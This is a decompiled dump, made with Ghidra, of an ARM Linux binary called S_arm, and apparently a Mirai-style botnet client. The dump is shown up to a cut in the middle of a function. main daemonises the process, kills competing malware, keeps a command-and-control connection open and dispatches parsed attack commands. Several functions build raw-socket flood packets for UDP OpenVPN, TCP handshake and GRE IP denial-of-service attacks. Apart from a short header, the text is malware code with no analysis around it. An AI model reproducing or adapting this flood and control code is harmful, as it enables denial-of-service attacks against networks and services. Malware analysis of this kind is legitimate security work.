/*
 * Decompilato con Ghidra 11.4.3
 * Programma: S_arm
 * Architettura: ARM:LE:32:v8
 * Filtro funzioni: .*
 */

// Selezione automatica: 63 di 1103 funzioni (stringhe di rete/processi/persistenza/attacco e `main`).

// ---- main @ 0001021c ----

undefined4 main(int param_1,undefined4 *param_2)

{
  ushort uVar1;
  ushort uVar2;
  undefined1 uVar3;
  undefined1 uVar4;
  undefined4 uVar5;
  size_t sVar6;
  __pid_t _Var7;
  ssize_t sVar8;
  int extraout_r1;
  int extraout_r1_00;
  void *__buf;
  uint uVar9;
  uint uVar10;
  undefined4 *puVar11;
  sockaddr *__addr;
  uint *puVar12;
  uint uVar13;
  char *__s;
  int iVar14;
  int iVar15;
  uint *puVar16;
  int *piVar17;
  ushort local_5f2;
  undefined4 local_5f0;
  undefined4 uStack_5ec;
  undefined4 local_5e8;
  undefined4 uStack_5e4;
  socklen_t local_5dc;
  undefined1 local_5d8;
  undefined1 local_5d7;
  void *local_5d4;
  undefined1 local_5d0;
  undefined4 local_5cc;
  char acStack_5c8 [32];
  sigset_t sStack_5a8;
  uint auStack_528 [32];
  uint auStack_4a8 [32];
  sockaddr local_428 [64];
  
  defend_binary();
  sigemptyset(&sStack_5a8);
  sigaddset(&sStack_5a8,2);
  sigprocmask(0,&sStack_5a8,(sigset_t *)0x0);
  signal(0x11,(__sighandler_t)0x1);
  signal(5,(__sighandler_t)(DAT_000108f0 + 0x10278));
  uVar5 = util_local_addr();
  iVar14 = DAT_000108f4 + 0x1028c;
  puVar11 = *(undefined4 **)(iVar14 + DAT_000108f8);
  *puVar11 = uVar5;
  iVar15 = DAT_00010900;
  __addr = *(sockaddr **)(iVar14 + DAT_000108fc);
  uVar3 = DAT_00010900._2_1_;
  uVar4 = DAT_00010900._3_1_;
  __addr->sa_family = (undefined2)DAT_00010900;
  __addr->sa_data[0] = uVar3;
  __addr->sa_data[1] = uVar4;
  *(int *)(__addr->sa_data + 2) = iVar15 + -0xa90f48f;
  table_init();
  *(int *)(DAT_00010904 + 0x102d4) = DAT_00010908 + 0x102d8;
  ensure_single_instance();
  util_zero(acStack_5c8,0x20);
  if ((param_1 == 2) && (sVar6 = util_strlen((char *)param_2[1]), (int)sVar6 < 0x20)) {
    util_strcpy(acStack_5c8,param_2[1]);
    __s = (char *)param_2[1];
    sVar6 = util_strlen(__s);
    util_zero(__s,sVar6);
  }
  iVar15 = DAT_00010910;
  iVar14 = DAT_0001090c + 0x10334;
  util_strcpy(*param_2,iVar14);
  prctl(0xf,iVar14);
  sVar6 = util_strlen((char *)(iVar15 + 0x10344));
  write(1,(char *)(iVar15 + 0x10344),sVar6);
  write(1,(void *)(DAT_00010914 + 0x10378),1);
  signal(0x11,(__sighandler_t)0x1);
  _Var7 = fork();
  if (0 < _Var7) {
    return 0;
  }
  _Var7 = setsid();
  iVar15 = 0;
  close(0);
  close(1);
  close(2);
  ioctl_keepalive();
  attack_init();
  puVar12 = (uint *)(DAT_00010918 + 0x103cc);
LAB_000103cc:
  while( true ) {
    do {
      memset(auStack_528,0,0x80);
      memset(auStack_4a8,0,0x80);
      uVar9 = *puVar12;
      if (uVar9 != 0xffffffff) {
        uVar13 = uVar9 + 0x1f;
        if (-1 < (int)uVar9) {
          uVar13 = uVar9;
        }
        auStack_528[(int)uVar13 >> 5] = 1 << (uVar9 & 0x1f);
      }
      piVar17 = (int *)(DAT_0001091c + 0x1043c);
      if (*piVar17 == -1) {
        iVar14 = socket(2,1,0);
        *piVar17 = iVar14;
        if (iVar14 != -1) {
          uVar9 = fcntl64(iVar14,3,0);
          fcntl64(iVar14,4,uVar9 | 0x800);
          (**(code **)(DAT_00010920 + 0x1048c))();
          *(undefined1 *)(DAT_00010924 + 0x104a0) = 1;
          connect(*piVar17,__addr,0x10);
        }
      }
      uVar10 = *(uint *)(DAT_00010928 + 0x104c0);
      uVar9 = 1 << (uVar10 & 0x1f);
      uVar13 = uVar10 + 0x1f;
      if (-1 < (int)uVar10) {
        uVar13 = uVar10;
      }
      iVar14 = (int)uVar13 >> 5;
      if (*(char *)(DAT_0001092c + 0x104e4) == '\0') {
        auStack_528[iVar14] = auStack_528[iVar14] | uVar9;
      }
      else {
        *(uint *)(local_428[-8].sa_data + iVar14 * 4 + -2) =
             *(uint *)(local_428[-8].sa_data + iVar14 * 4 + -2) | uVar9;
      }
      uVar9 = *(uint *)(DAT_00010930 + 0x10520);
      if ((int)*(uint *)(DAT_00010930 + 0x10520) <= (int)uVar10) {
        uVar9 = uVar10;
      }
      local_5e8 = 0;
      uStack_5e4 = 0;
      local_5f0 = 10;
      uStack_5ec = 0;
      iVar14 = __select64(uVar9 + 1,auStack_528,auStack_4a8,0,&local_5f0);
    } while (iVar14 == -1);
    if (iVar14 == 0) {
      local_428[0]._0_4_ = local_428[0]._0_4_ & 0xffff0000;
      __aeabi_idivmod(iVar15,6);
      iVar15 = iVar15 + 1;
      if (extraout_r1 == 0) {
        send(*(int *)(DAT_00010934 + 0x10598),local_428,2,0x4000);
      }
    }
    uVar9 = *(uint *)(DAT_00010938 + 0x105b4);
    if (uVar9 != 0xffffffff) {
      uVar13 = uVar9 + 0x1f;
      if (-1 < (int)uVar9) {
        uVar13 = uVar9;
      }
      if ((auStack_528[(int)uVar13 >> 5] & 1 << (uVar9 & 0x1f)) != 0) {
        local_5dc = 0x10;
        accept(uVar9,local_428,&local_5dc);
        huawei_kill();
        nvr_scanner_kill();
        attack_kill_all();
        kill(-_Var7,9);
        exit(0);
      }
    }
    puVar16 = (uint *)(DAT_00010940 + 0x10634);
    uVar9 = *puVar16;
    if (*(char *)(DAT_0001093c + 0x1062c) == '\0') goto LAB_00010734;
    *(char *)(DAT_0001093c + 0x1062c) = '\0';
    uVar13 = uVar9 + 0x1f;
    if (-1 < (int)uVar9) {
      uVar13 = uVar9;
    }
    if ((*(uint *)(local_428[-8].sa_data + ((int)uVar13 >> 5) * 4 + -2) & 1 << (uVar9 & 0x1f)) == 0)
    break;
    local_5dc = 0;
    local_428[0].sa_family = 4;
    local_428[0].sa_data[0] = '\0';
    local_428[0].sa_data[1] = '\0';
    getsockopt(uVar9,1,4,&local_5dc,(socklen_t *)local_428);
    if (local_5dc == 0) {
      sVar6 = util_strlen(acStack_5c8);
      local_5f2 = CONCAT11(local_5f2._1_1_,(char)sVar6);
      uVar5 = util_local_addr();
      __buf = (void *)(DAT_00010944 + 0x106f4);
      *puVar11 = uVar5;
      send(*puVar16,__buf,4,0x4000);
      send(*puVar16,&local_5f2,1,0x4000);
      if ((byte)local_5f2 != 0) {
        send(*puVar16,acStack_5c8,(uint)(byte)local_5f2,0x4000);
      }
    }
    else {
      close(*puVar16);
      *puVar16 = 0xffffffff;
      uVar5 = rand_next();
      __aeabi_uidivmod(uVar5,10);
      sleep(extraout_r1_00 + 1);
    }
  }
  goto LAB_00010670;
LAB_00010734:
  if (uVar9 == 0xffffffff) goto LAB_000103cc;
  uVar13 = uVar9 + 0x1f;
  if (-1 < (int)uVar9) {
    uVar13 = uVar9;
  }
  if ((auStack_528[(int)uVar13 >> 5] & 1 << (uVar9 & 0x1f)) == 0) goto LAB_000103cc;
  piVar17 = __errno_location();
  iVar14 = DAT_00010948;
  *piVar17 = 0;
  sVar8 = recv(*puVar16,&local_5f2,2,iVar14);
  if (sVar8 != -1) {
    if (sVar8 == 0) goto LAB_00010670;
    if (local_5f2 == 0) {
      recv(*puVar16,&local_5f2,2,0x4000);
      goto LAB_000103cc;
    }
    uVar2 = local_5f2 >> 8;
    uVar1 = local_5f2 << 8;
    local_5f2 = uVar2 | uVar1;
    if (0x400 < (uVar2 | uVar1)) {
      close(*puVar16);
      *puVar16 = 0xffffffff;
    }
    iVar14 = DAT_0001094c;
    *piVar17 = 0;
    sVar8 = recv(*(int *)(iVar14 + 0x10820),local_428,(uint)local_5f2,DAT_00010948);
    if (sVar8 != -1) {
      if (sVar8 != 0) {
        recv(*(int *)(iVar14 + 0x10820),&local_5f2,2,0x4000);
        uVar9 = (uint)(local_5f2 >> 8) | (local_5f2 & 0xff) << 8;
        if (1 < uVar9) {
          uVar9 = uVar9 - 2 & 0xffff;
        }
        local_5f2 = (ushort)uVar9;
        recv(*(int *)(DAT_00010950 + 0x10888),local_428,uVar9,0x4000);
        iVar14 = attack_parse(local_428,local_5f2,&local_5dc);
        if (iVar14 == 0) {
          attack_start(local_5dc,local_5d8,local_5d7,local_5d4,local_5d0,local_5cc);
          free(local_5d4);
        }
        goto LAB_000103cc;
      }
      goto LAB_00010670;
    }
  }
  if (*piVar17 == 4 || *piVar17 == 0xb) goto LAB_000103cc;
LAB_00010670:
  teardown_connection();
  goto LAB_000103cc;
}

// ---- deregister_tm_clones @ 000109ec ----

void deregister_tm_clones(void)

{
  if (DAT_00010a10 == DAT_00010a0c) {
    return;
  }
  if (DAT_00010a14 == (code *)0x0) {
    return;
  }
  (*DAT_00010a14)();
  return;
}

// ---- register_tm_clones @ 00010a18 ----

void register_tm_clones(void)

{
  if ((DAT_00010a48 - DAT_00010a44 >> 2) - (DAT_00010a48 - DAT_00010a44 >> 0x1f) >> 1 == 0) {
    return;
  }
  if (DAT_00010a4c == (code *)0x0) {
    return;
  }
  (*DAT_00010a4c)();
  return;
}

// ---- add_attack @ 00010ac8 ----

void add_attack(undefined1 param_1,undefined4 param_2)

{
  byte bVar1;
  int iVar2;
  undefined4 *puVar3;
  void *pvVar4;
  undefined4 *puVar5;
  byte *pbVar6;
  
  puVar3 = (undefined4 *)calloc(1,8);
  *(undefined1 *)(puVar3 + 1) = param_1;
  iVar2 = DAT_00010b28;
  *puVar3 = param_2;
  pbVar6 = (byte *)(iVar2 + 0x10af4);
  puVar5 = (undefined4 *)(DAT_00010b2c + 0x10b04);
  pvVar4 = realloc((void *)*puVar5,(*pbVar6 + 1) * 4);
  bVar1 = *pbVar6;
  *pbVar6 = bVar1 + 1;
  *puVar5 = pvVar4;
  *(undefined4 **)((int)pvVar4 + (uint)bVar1 * 4) = puVar3;
  return;
}

// ---- attack_init @ 00010b30 ----

undefined4 attack_init(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  undefined4 uVar1;
  int iVar2;
  
  iVar2 = DAT_00010cb0 + 0x10b44;
  uVar1 = *(undefined4 *)(iVar2 + DAT_00010cb4);
  add_attack(1,uVar1,param_3,uVar1,param_1,uVar1);
  add_attack(4,*(undefined4 *)(iVar2 + DAT_00010cb8));
  add_attack(9,*(undefined4 *)(iVar2 + DAT_00010cbc));
  add_attack(2,*(undefined4 *)(iVar2 + DAT_00010cc0));
  add_attack(3,*(undefined4 *)(iVar2 + DAT_00010cc4));
  add_attack(5,*(undefined4 *)(iVar2 + DAT_00010cc8));
  add_attack(6,*(undefined4 *)(iVar2 + DAT_00010ccc));
  add_attack(10,*(undefined4 *)(iVar2 + DAT_00010cd0));
  add_attack(7,*(undefined4 *)(iVar2 + DAT_00010cd4));
  add_attack(8,*(undefined4 *)(iVar2 + DAT_00010cd8));
  add_attack(0xb,*(undefined4 *)(iVar2 + DAT_00010cdc));
  add_attack(0xd,*(undefined4 *)(iVar2 + DAT_00010ce0));
  add_attack(0xc,*(undefined4 *)(iVar2 + DAT_00010ce4));
  add_attack(0xe,*(undefined4 *)(iVar2 + DAT_00010ce8));
  add_attack(0xf,*(undefined4 *)(iVar2 + DAT_00010cec));
  return 1;
}

// ---- attack_kill_all @ 00010cf0 ----

void attack_kill_all(void)

{
  int iVar1;
  __pid_t *p_Var2;
  
  iVar1 = 3;
  p_Var2 = (__pid_t *)(DAT_00010d28 + 0x10d04);
  do {
    if (*p_Var2 != 0) {
      kill(*p_Var2,9);
    }
    iVar1 = iVar1 + -1;
    *p_Var2 = 0;
    p_Var2 = p_Var2 + 1;
  } while (iVar1 != 0);
  return;
}

// ---- attack_start @ 00010d2c ----

void attack_start(uint param_1,uint param_2,undefined4 param_3,undefined4 param_4,undefined1 param_5
                 ,undefined4 param_6)

{
  __pid_t _Var1;
  undefined4 *puVar2;
  int iVar3;
  
  _Var1 = fork();
  iVar3 = DAT_00010e20 + 0x10d54;
  **(__pid_t **)(iVar3 + DAT_00010e24) = _Var1;
  if (0 < _Var1 || _Var1 == -1) {
    return;
  }
  _Var1 = fork();
  **(__pid_t **)(iVar3 + DAT_00010e28) = _Var1;
  if (_Var1 != -1) {
    if (_Var1 == 0) {
      sleep(param_1);
      _Var1 = getppid();
      kill(_Var1,9);
    }
    else {
      for (iVar3 = 0; iVar3 < (int)(uint)*(byte *)(DAT_00010e2c + 0x10db8); iVar3 = iVar3 + 1) {
        puVar2 = *(undefined4 **)(*(int *)(DAT_00010e30 + 0x10dc4) + iVar3 * 4);
        if (*(byte *)(puVar2 + 1) == param_2) {
          (*(code *)*puVar2)(param_3,param_4,param_5,param_6);
          break;
        }
      }
      sleep(5);
    }
  }
  exit(0);
}

// ---- attack_get_opt_str @ 00010e34 ----

undefined4 attack_get_opt_str(uint param_1,undefined4 *param_2,uint param_3,undefined4 param_4)

{
  uint uVar1;
  
  uVar1 = 0;
  if (param_1 == 0) {
    return param_4;
  }
  do {
    if (*(byte *)(param_2 + 1) == param_3) {
      return *param_2;
    }
    uVar1 = uVar1 + 1;
    param_2 = param_2 + 2;
  } while (uVar1 < param_1);
  return param_4;
}

// ---- attack_get_opt_int @ 00010e78 ----

undefined4 attack_get_opt_int(void)

{
  int iVar1;
  undefined4 uVar2;
  undefined4 in_r3;
  
  iVar1 = attack_get_opt_str();
  if (iVar1 != 0) {
    uVar2 = __isoc23_strtol(iVar1,0,10);
    return uVar2;
  }
  return in_r3;
}

// ---- attack_get_opt_ip @ 00010ea8 ----

in_addr_t attack_get_opt_ip(void)

{
  char *__cp;
  in_addr_t iVar1;
  in_addr_t in_r3;
  
  __cp = (char *)attack_get_opt_str();
  if (__cp != (char *)0x0) {
    iVar1 = inet_addr(__cp);
    return iVar1;
  }
  return in_r3;
}

// ---- attack_parse @ 00010f10 ----

undefined4 attack_parse(undefined4 *param_1,uint param_2,undefined4 *param_3)

{
  undefined1 uVar1;
  byte bVar2;
  undefined4 uVar3;
  undefined2 *puVar4;
  void *pvVar5;
  undefined4 *puVar6;
  uint uVar7;
  int iVar8;
  uint uVar9;
  uint uVar10;
  undefined4 *puVar11;
  undefined1 *puVar12;
  undefined1 *puVar13;
  int iVar14;
  
  if (param_2 < 4) {
    return 0xffffffff;
  }
  uVar3 = __bswapsi2(*param_1);
  *param_3 = uVar3;
  if ((param_2 != 4) && (*(undefined1 *)(param_3 + 1) = *(undefined1 *)(param_1 + 1), param_2 != 5))
  {
    puVar11 = (undefined4 *)((int)param_1 + 6);
    uVar9 = (uint)*(byte *)((int)param_1 + 5);
    *(byte *)((int)param_3 + 5) = *(byte *)((int)param_1 + 5);
    if ((uVar9 != 0) && (uVar10 = uVar9 * 5, uVar10 <= param_2 - 6)) {
      puVar4 = (undefined2 *)calloc(uVar9,0x18);
      uVar7 = 0;
      param_3[2] = puVar4;
      puVar6 = puVar11;
      do {
        uVar3 = *puVar6;
        uVar7 = uVar7 + 1;
        uVar1 = *(undefined1 *)(puVar6 + 1);
        *(undefined4 *)(puVar4 + 8) = uVar3;
        *(undefined1 *)(puVar4 + 10) = uVar1;
        *puVar4 = 2;
        *(undefined4 *)(puVar4 + 2) = uVar3;
        puVar4 = puVar4 + 0xc;
        puVar6 = (undefined4 *)((int)puVar6 + 5);
      } while (uVar7 < uVar9);
      iVar8 = (param_2 - 6) + uVar9 * -5;
      if (iVar8 != 0) {
        bVar2 = *(byte *)((int)puVar11 + uVar10);
        *(byte *)(param_3 + 3) = bVar2;
        if (bVar2 != 0) {
          pvVar5 = calloc((uint)bVar2,8);
          puVar12 = (undefined1 *)((int)puVar11 + uVar10 + 1);
          iVar8 = iVar8 + -1;
          param_3[4] = pvVar5;
          for (uVar9 = 0; uVar9 < *(byte *)(param_3 + 3); uVar9 = uVar9 + 1) {
            if (iVar8 == 0) goto LAB_0001105c;
            iVar14 = param_3[4];
            *(undefined1 *)(iVar14 + uVar9 * 8 + 4) = *puVar12;
            if (iVar8 == 1) goto LAB_0001105c;
            uVar10 = (uint)(byte)puVar12[1];
            puVar13 = puVar12 + 2;
            if (iVar8 - 2U < uVar10) goto LAB_0001105c;
            pvVar5 = calloc(uVar10 + 1,1);
            puVar12 = puVar13 + uVar10;
            iVar8 = (iVar8 - 2U) - uVar10;
            *(void **)(iVar14 + uVar9 * 8) = pvVar5;
            util_memcpy(pvVar5,puVar13,uVar10);
          }
        }
        return 0;
      }
LAB_0001105c:
      free((void *)param_3[2]);
      free_opts(param_3[4],*(undefined1 *)(param_3 + 3));
    }
  }
  return 0xffffffff;
}

// ---- attack_udp_openvpn @ 00011154 ----

void attack_udp_openvpn(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  ushort uVar1;
  int *piVar2;
  ushort uVar3;
  int *piVar4;
  uint uVar5;
  uint uVar6;
  int __fd;
  undefined4 uVar7;
  int iVar8;
  uint uVar9;
  int *piVar10;
  void *__buf;
  int iVar11;
  sockaddr local_48;
  sockaddr local_38;
  
  piVar4 = (int *)calloc(param_1,4);
  uVar9 = DAT_000112b4;
  uVar5 = attack_get_opt_int(param_3,param_4,7,DAT_000112b4);
  uVar6 = attack_get_opt_int(param_3,param_4,6,uVar9);
  if (uVar9 == (uVar6 & 0xffff)) {
    uVar3 = rand_next();
  }
  else {
    uVar3 = (ushort)(byte)(uVar6 >> 8) | (ushort)((uVar6 & 0xffff) << 8);
  }
  iVar11 = 0;
  uVar1 = (ushort)((uVar5 & 0xffff) >> 8) | (ushort)((uVar5 & 0xffff) << 8);
  while( true ) {
    if ((int)param_1 <= iVar11) {
      __buf = (void *)(DAT_000112b8 + 0x111e8);
      piVar2 = piVar4;
      do {
        do {
          piVar10 = piVar2;
          piVar2 = piVar4;
        } while (piVar10 == piVar4 + param_1);
        send(*piVar10,__buf,0x36,0x4000);
        piVar2 = piVar10 + 1;
      } while( true );
    }
    __fd = socket(2,2,0);
    piVar4[iVar11] = __fd;
    if (__fd == -1) break;
    local_48.sa_data[2] = '\0';
    local_48.sa_data[3] = '\0';
    local_48.sa_data[4] = '\0';
    local_48.sa_data[5] = '\0';
    local_48.sa_family = 2;
    local_48.sa_data._0_2_ = uVar3;
    bind(__fd,&local_48,0x10);
    uVar7 = *(undefined4 *)(param_2 + 0x10);
    local_38.sa_family = 2;
    local_38.sa_data._0_2_ = uVar1;
    if (*(byte *)(param_2 + 0x14) < 0x20) {
      iVar8 = __bswapsi2();
      uVar9 = rand_next();
      uVar7 = __bswapsi2(iVar8 + (uVar9 >> (uint)*(byte *)(param_2 + 0x14)));
    }
    local_38.sa_data._2_4_ = uVar7;
    connect(__fd,&local_38,0x10);
    iVar11 = iVar11 + 1;
    param_2 = param_2 + 0x18;
  }
  exit(1);
}

// ---- attack_handshake @ 000112bc ----

void attack_handshake(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined2 uVar1;
  undefined4 uVar2;
  undefined1 uVar3;
  undefined1 uVar4;
  char cVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  byte bVar10;
  byte bVar11;
  char cVar12;
  undefined2 uVar13;
  ushort uVar14;
  void *pvVar15;
  void *pvVar16;
  uint uVar17;
  uint uVar18;
  int iVar19;
  int __fd;
  int iVar20;
  int iVar21;
  undefined4 uVar22;
  undefined4 uVar23;
  undefined1 *puVar24;
  uint uVar25;
  sockaddr *__addr;
  undefined4 *puVar26;
  int iVar27;
  int iVar28;
  void *__buf;
  size_t __size;
  undefined8 uVar29;
  undefined8 uVar30;
  undefined1 *local_1a0;
  int local_150 [2];
  sockaddr local_148;
  sockaddr sStack_138;
  undefined1 auStack_128 [20];
  ushort local_114;
  byte local_107;
  
  iVar28 = DAT_000118fc + 0x112d4;
  pvVar15 = calloc(param_1,0x10);
  pvVar16 = calloc(param_1,4);
  uVar3 = attack_get_opt_int(param_3,param_4,2,0);
  uVar17 = attack_get_opt_int(param_3,param_4,3,DAT_00011900);
  uVar4 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar5 = attack_get_opt_int(param_3,param_4,5,1);
  uVar18 = attack_get_opt_int(param_3,param_4,7,DAT_00011900);
  bVar6 = attack_get_opt_int(param_3,param_4,0xb,0);
  bVar7 = attack_get_opt_int(param_3,param_4,0xc,1);
  bVar8 = attack_get_opt_int(param_3,param_4,0xd,1);
  bVar9 = attack_get_opt_int(param_3,param_4,0xe,0);
  bVar10 = attack_get_opt_int(param_3,param_4,0xf,0);
  bVar11 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar19 = attack_get_opt_int(param_3,param_4,0,0x300);
  cVar12 = attack_get_opt_int(param_3,param_4,1);
  __fd = socket(2,3,6);
  if (__fd == -1) {
    do {
      sleep(1);
    } while( true );
  }
  local_150[0] = 1;
  iVar20 = setsockopt(__fd,0,3,local_150,4);
  if (iVar20 == -1) {
    close(__fd);
    do {
      sleep(1);
    } while( true );
  }
  uVar17 = uVar17 & 0xffff;
  local_150[0] = 0;
  do {
    if ((int)param_1 <= local_150[0]) {
      iVar28 = iVar19 + 0x14;
      do {
        for (local_150[0] = 0; local_150[0] < (int)param_1; local_150[0] = local_150[0] + 1) {
          __buf = *(void **)((int)pvVar16 + local_150[0] * 4);
          if (uVar17 == DAT_00011900) {
            uVar13 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar13;
          }
          if (cVar12 != '\0') {
            rand_str((int)__buf + 0x28,iVar19);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar13 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 0x24) = 0;
          uVar18 = *(uint *)((int)pvVar15 + local_150[0] * 0x10 + 4);
          *(uint *)((int)pvVar15 + local_150[0] * 0x10 + 4) = uVar18 + 1;
          uVar25 = *(uint *)((int)pvVar15 + local_150[0] * 0x10 + 8);
          *(uint *)((int)__buf + 0x18) = (uVar18 << 0x10) >> 0x18 | (uVar18 & 0xff) << 8;
          *(uint *)((int)__buf + 0x1c) =
               (uint)*(byte *)((int)pvVar15 + local_150[0] * 0x10 + 9) | (uVar25 & 0xff) << 8;
          *(undefined2 *)((int)__buf + 10) = uVar13;
          uVar13 = checksum_tcpudp(__buf,(int)__buf + 0x14,
                                   (uint)(iVar28 * 0x10000) >> 0x18 | iVar28 * 0x100 & 0xffffU,
                                   iVar28);
          __addr = (sockaddr *)(local_150[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          *(undefined2 *)((int)__buf + 0x24) = uVar13;
          sendto(__fd,__buf,iVar19 + 0x28,0x4000,__addr,0x10);
        }
      } while( true );
    }
    while (iVar20 = socket(2,1,0), iVar20 != -1) {
      uVar25 = fcntl64(iVar20,3,0);
      fcntl64(iVar20,4,uVar25 | 0x800);
      local_148.sa_family = 2;
      iVar27 = local_150[0] * 0x18 + param_2;
      iVar21 = *(int *)(iVar27 + 0x10);
      if (*(byte *)(iVar27 + 0x14) < 0x20) {
        iVar21 = __bswapsi2();
        uVar25 = rand_next();
        iVar21 = __bswapsi2(iVar21 + (uVar25 >>
                                     (uint)*(byte *)(local_150[0] * 0x18 + param_2 + 0x14)));
      }
      local_148.sa_data._2_4_ = iVar21;
      uVar14 = (ushort)(byte)(uVar18 >> 8) | (ushort)((uVar18 << 0x10) >> 8);
      if ((uVar18 & 0xffff) == DAT_00011900) {
        uVar14 = rand_next();
      }
      local_148.sa_data._0_2_ = uVar14;
      connect(iVar20,&local_148,0x10);
      uVar29 = __time64(0);
      do {
        local_150[1] = 0x10;
        uVar25 = recvfrom(__fd,auStack_128,0x100,0x4000,&sStack_138,(socklen_t *)(local_150 + 1));
        uVar2 = local_148.sa_data._2_4_;
        uVar13 = local_148.sa_data._0_2_;
        iVar21 = local_150[0];
        if (uVar25 == 0xffffffff) {
          return;
        }
        if (((sStack_138.sa_data._2_4_ == local_148.sa_data._2_4_) && (0x28 < uVar25)) &&
           (local_114 == local_148.sa_data._0_2_)) {
          if ((local_107 & 0x12) == 0x12) {
            *(undefined4 *)((int)pvVar15 + local_150[0] * 0x10) = local_148.sa_data._2_4_;
            __size = iVar19 + 0x28;
            uVar22 = __bswapsi2(*(undefined4 *)(local_1a0 + 4));
            *(undefined4 *)((int)pvVar15 + iVar21 * 0x10 + 4) = uVar22;
            uVar23 = __bswapsi2(*(undefined4 *)(local_1a0 + 8));
            uVar1 = *(undefined2 *)(local_1a0 + 2);
            *(undefined2 *)((int)pvVar15 + iVar21 * 0x10 + 0xe) = uVar13;
            *(undefined2 *)((int)pvVar15 + iVar21 * 0x10 + 0xc) = uVar1;
            *(undefined4 *)((int)pvVar15 + iVar21 * 0x10 + 8) = uVar23;
            puVar24 = (undefined1 *)malloc(__size);
            *(undefined1 **)((int)pvVar16 + iVar21 * 4) = puVar24;
            local_1a0 = puVar24 + 0x14;
            *puVar24 = 0x45;
            puVar24[1] = uVar3;
            puVar24[8] = uVar4;
            *(ushort *)(puVar24 + 2) =
                 (ushort)(byte)(__size * 0x10000 >> 0x18) | (short)__size * 0x100;
            *(ushort *)(puVar24 + 4) = (ushort)(uVar17 >> 8) | (ushort)(uVar17 << 8);
            if (cVar5 != '\0') {
              *(undefined2 *)(puVar24 + 6) = 0x40;
            }
            puVar24[9] = 6;
            puVar26 = *(undefined4 **)(iVar28 + DAT_00011904);
            *(undefined2 *)(puVar24 + 0x16) = uVar13;
            *(undefined4 *)(puVar24 + 0xc) = *puVar26;
            *(undefined4 *)(puVar24 + 0x10) = uVar2;
            *(ushort *)(puVar24 + 0x20) = *(ushort *)(puVar24 + 0x20) & 0xee0f | 0x1180;
            *(undefined2 *)(puVar24 + 0x14) = uVar1;
            *(undefined4 *)(puVar24 + 0x18) = uVar23;
            *(undefined4 *)(puVar24 + 0x1c) = uVar22;
            uVar13 = rand_next();
            puVar24[0x21] =
                 bVar11 & 1 | (bVar10 & 1) << 1 | (bVar9 & 1) << 2 | (bVar8 & 1) << 3 |
                 (bVar7 & 1) << 4 | (bVar6 & 1) << 5 | puVar24[0x21] & 0xc0;
            *(undefined2 *)(puVar24 + 0x22) = uVar13;
            rand_str(puVar24 + 0x28,iVar19);
            goto LAB_000118c8;
          }
          if ((local_107 & 5) != 0) break;
        }
        uVar30 = __time64(0);
      } while ((int)((int)((ulonglong)uVar30 >> 0x20) -
                    ((int)((ulonglong)uVar29 >> 0x20) + (uint)((uint)uVar30 < (uint)uVar29))) <
               (int)(uint)((uint)uVar30 - (uint)uVar29 < 0xb));
      close(iVar20);
    }
LAB_000118c8:
    local_150[0] = local_150[0] + 1;
  } while( true );
}

// ---- attack_gre_ip @ 00011908 ----

void attack_gre_ip(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  undefined1 uVar2;
  undefined1 uVar3;
  char cVar4;
  char cVar5;
  char cVar6;
  short sVar7;
  undefined2 uVar8;
  void *pvVar9;
  uint uVar10;
  uint uVar11;
  uint uVar12;
  uint uVar13;
  int __fd;
  int iVar14;
  uint uVar15;
  undefined4 uVar16;
  undefined1 *puVar17;
  int iVar18;
  sockaddr *__addr;
  void *__buf;
  int iVar19;
  int local_2c [2];
  
  pvVar9 = calloc(param_1,4);
  iVar19 = DAT_00011db0 + 72000;
  uVar2 = attack_get_opt_int(param_3,param_4,2,0);
  uVar10 = attack_get_opt_int(param_3,param_4,3,DAT_00011db4);
  uVar3 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar4 = attack_get_opt_int(param_3,param_4,5,1);
  uVar11 = attack_get_opt_int(param_3,param_4,6,DAT_00011db4);
  uVar12 = attack_get_opt_int(param_3,param_4,7,DAT_00011db4);
  uVar13 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar5 = attack_get_opt_int(param_3,param_4,1);
  cVar6 = attack_get_opt_int(param_3,param_4,0x13,0);
  iVar19 = attack_get_opt_int(param_3,param_4,0x19,**(undefined4 **)(iVar19 + DAT_00011db8));
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar14 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar14 != -1) {
      uVar15 = uVar13 & 0xffff;
      uVar10 = uVar10 & 0xffff;
      uVar11 = uVar11 & 0xffff;
      uVar12 = uVar12 & 0xffff;
      iVar14 = 0;
      while (uVar1 = DAT_00011db4, iVar14 < (int)param_1) {
        local_2c[0] = iVar14;
        puVar17 = (undefined1 *)calloc(DAT_00011dbc,4);
        *puVar17 = 0x45;
        *(ushort *)(puVar17 + 2) =
             (ushort)(byte)((uVar15 + 0x34) * 0x10000 >> 0x18) | (short)(uVar15 + 0x34) * 0x100;
        *(undefined1 **)((int)pvVar9 + iVar14 * 4) = puVar17;
        *(ushort *)(puVar17 + 4) = (ushort)(uVar10 >> 8) | (ushort)(uVar10 << 8);
        puVar17[8] = uVar3;
        if (cVar4 != '\0') {
          *(undefined2 *)(puVar17 + 6) = 0x40;
        }
        *(int *)(puVar17 + 0xc) = iVar19;
        puVar17[9] = 0x2f;
        *(undefined4 *)(puVar17 + 0x10) = *(undefined4 *)(iVar14 * 0x18 + param_2 + 0x10);
        *(undefined2 *)(puVar17 + 0x16) = 8;
        puVar17[0x18] = 0x45;
        puVar17[1] = uVar2;
        puVar17[0x19] = uVar2;
        *(ushort *)(puVar17 + 0x1a) =
             (ushort)(byte)((uVar15 + 0x1c) * 0x10000 >> 0x18) | (short)(uVar15 + 0x1c) * 0x100;
        *(ushort *)(puVar17 + 0x1c) = (ushort)(byte)(~uVar10 >> 8) | (ushort)(~uVar10 << 8);
        if (cVar4 != '\0') {
          *(undefined2 *)(puVar17 + 0x1e) = 0x40;
        }
        puVar17[0x20] = uVar3;
